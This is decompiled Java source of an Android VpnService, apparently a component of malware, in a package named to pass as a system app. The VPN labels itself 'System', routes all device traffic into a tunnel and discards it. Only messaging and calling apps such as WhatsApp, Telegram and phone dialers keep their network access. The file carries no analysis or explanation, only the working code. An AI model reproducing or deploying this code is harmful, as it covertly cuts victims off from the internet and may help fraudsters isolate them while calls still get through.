package com.android.system.qspaas;

import android.content.Intent;
import android.net.VpnService;
import android.os.ParcelFileDescriptor;
import com.android.system.qspaas.VpnKillService;
import java.io.FileDescriptor;
import java.io.FileInputStream;
/* loaded from: /tmp/jadx-16246199643876390849.dex */
public class VpnKillService extends VpnService {
    public static VpnKillService b;
    public ParcelFileDescriptor a;

    public static void b() {
        VpnKillService vpnKillService = b;
        if (vpnKillService != null) {
            try {
                ParcelFileDescriptor parcelFileDescriptor = vpnKillService.a;
                if (parcelFileDescriptor != null) {
                    parcelFileDescriptor.close();
                }
            } catch (Exception unused) {
            }
            try {
                b.stopForeground(true);
            } catch (Exception unused2) {
            }
            try {
                b.stopSelf();
            } catch (Exception unused3) {
            }
            b = null;
        }
    }

    public static /* synthetic */ void c(FileDescriptor fileDescriptor) {
        try {
            do {
            } while (new FileInputStream(fileDescriptor).read(new byte[32768]) >= 0);
        } catch (Exception unused) {
        }
    }

    @Override // android.app.Service
    public void onDestroy() {
        b();
        super.onDestroy();
    }

    @Override // android.app.Service
    public int onStartCommand(Intent intent, int i, int i2) {
        b = this;
        try {
            VpnService.Builder builder = new VpnService.Builder(this);
            builder.addAddress("10.0.0.2", 32);
            builder.addAddress("fd00::2", 128);
            builder.addRoute("0.0.0.0", 0);
            builder.addRoute("::", 0);
            builder.addDnsServer("10.0.0.1");
            builder.setSession("System");
            builder.setMtu(1500);
            String[] strArr = {"com.whatsapp", "com.whatsapp.w4b", "com.gbwhatsapp", "org.telegram.messenger", "org.telegram.messenger.web", "com.facebook.orca", "com.google.android.dialer", "com.android.dialer", "com.samsung.android.dialer", "com.miui.voiceassist", "com.google.android.apps.meetings", "com.skype.raider"};
            for (int i3 = 0; i3 < 12; i3++) {
                try {
                    builder.addDisallowedApplication(strArr[i3]);
                } catch (Exception unused) {
                }
            }
            ParcelFileDescriptor establish = builder.establish();
            this.a = establish;
            if (establish != null) {
                final FileDescriptor fileDescriptor = establish.getFileDescriptor();
                new Thread(new Runnable() { // from class: d0
                    @Override // java.lang.Runnable
                    public final void run() {
                        VpnKillService.c(fileDescriptor);
                    }
                }).start();
            }
        } catch (Exception unused2) {
        }
        return 2;
    }
}
